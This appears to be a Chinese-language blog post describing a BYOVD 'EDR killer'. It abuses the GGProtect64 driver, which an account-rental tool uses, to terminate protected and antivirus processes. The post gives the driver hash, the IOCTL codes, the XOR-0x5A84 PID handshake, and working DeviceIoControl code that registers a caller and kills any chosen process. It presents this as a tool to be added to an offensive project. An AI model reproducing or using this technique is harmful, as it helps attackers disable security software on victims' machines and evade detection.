# BYOVD 新增租号器利用的Killer

---

BYOVD中很多包含可利用的Killer结束一些PPL或者保护EDR/AV进程。

这里介绍的一个是租号器使用的驱动，驱动功能很丰富，充斥着大量的日志输出。。。

设备名称

GGProtect64

sha256

0aa69aee93c6be9bc82680a7df99c114591038ae02e6666fc6e42acb09643111

0x223C14

IOCTL_DRIVER_LOAD  需要注意，有坑

0x223c04

Kill Process

这个驱动的

Dispatch（

14000A480

）函数巨大无比

```
NTSTATUS __fastcall Dispatch(  PDEVICE_OBJECT DeviceObject,   IRP *Irp)
```

使用ida定位的话，IOCTL CODE计算相当麻烦，可以配合使用软件

Binary Ninja 进行分析，应用层如果想使用这个驱动的话，在创建设备之后，需要发送一个IOCTL_DRIVER_LOAD 控制码，需要注意的是发送数据这块

使用 

Binary Ninja 查看对应的位置

请求的时候把进程的PID 异或 0x

5A84 备用用于验证使用

所以在创建设备时我们需要这样编写代码

```
DWORD dwRequest = GetCurrentProcessId() ^ 0x5A84;    DWORD dwResult = 0;    DeviceIoControl(hDevice,                0x223C14,                        &dwRequest,                 sizeof(dwRequest),                 NULL,                 0,                &dwResult,                 NULL);
```

Killer 使用的依旧是函数

ZwTerminateProcess

控制码的计算依旧优先使用软件

Binary Ninja查看，比较容易获得

Process Killer

```
BOOL KillProcess(DWORD pid) {      DWORD dwResult = 0;      return DeviceIoControl(hDevice,                          0x223c04,                                 &pid,                          sizeof(pid),                                 NULL,                          0,                          &dwResult,                          NULL);  }
```

这个驱动后面会加入到项目：

中，请多多关注，点亮星星⭐